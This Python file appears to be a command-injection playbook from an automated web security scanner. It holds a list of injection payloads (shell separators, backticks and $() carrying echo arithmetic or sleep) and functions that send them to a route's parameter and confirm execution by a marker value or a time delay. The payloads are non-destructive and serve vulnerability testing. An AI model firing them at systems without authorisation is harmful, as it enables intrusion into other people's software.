"""OS command injection. Non-destructive proof: inject shell arithmetic whose result (1337) cannot appear
unless the shell ran it, because the payload text itself never contains 1337."""
import httpx

from .base import ctx_of, send, slower, with_ctx

NAME, LABEL = "cmdi", "command injection"
MARK = "1337"
PAYLOADS = ["; echo $((7*191))", "$(echo $((7*191)))", "| echo $((7*191))", "`echo $((7*191))`", "&& echo $((7*191))"]
TIMED = ["; sleep 3", "$(sleep 3)", "| sleep 3", "`sleep 3`", "&& sleep 3"]  # blind: the app prints no command output
PAYLOADS += TIMED
BENIGN = "secagent"


def make_exploit(route, param, payload=PAYLOADS[0], legit="localhost", cfg=None, ctx=None):
    return with_ctx({"playbook": NAME, "route": route, "param": param, "payload": payload, "legit": legit}, ctx)


def _hit(base, route, param, payload, c=None):
    c = c or {}
    if payload in TIMED:
        return slower(base, route, param, BENIGN, payload, c)
    b, a = send(base, route, param, BENIGN, **c), send(base, route, param, payload, **c)
    return MARK not in b.text and MARK in a.text and a.status_code < 500


def probe(base, route, param, cfg=None, ctx=None) -> str:
    try:
        return "candidate" if any(_hit(base, route, param, p, ctx) for p in PAYLOADS) else "clean"
    except httpx.HTTPError:
        return "skipped"


def replay(base, exploit, cfg=None) -> dict:
    r, p, c = exploit["route"], exploit["param"], ctx_of(exploit)
    exploited = _hit(base, r, p, exploit["payload"], c)
    legit = send(base, r, p, exploit["legit"], **c)
    return {"exploited": exploited, "legit_ok": legit.status_code < 500 and len(legit.text) > 0,  # blind apps do not echo the value
            "summary": f"payload executed={exploited}, legit status={legit.status_code}"}
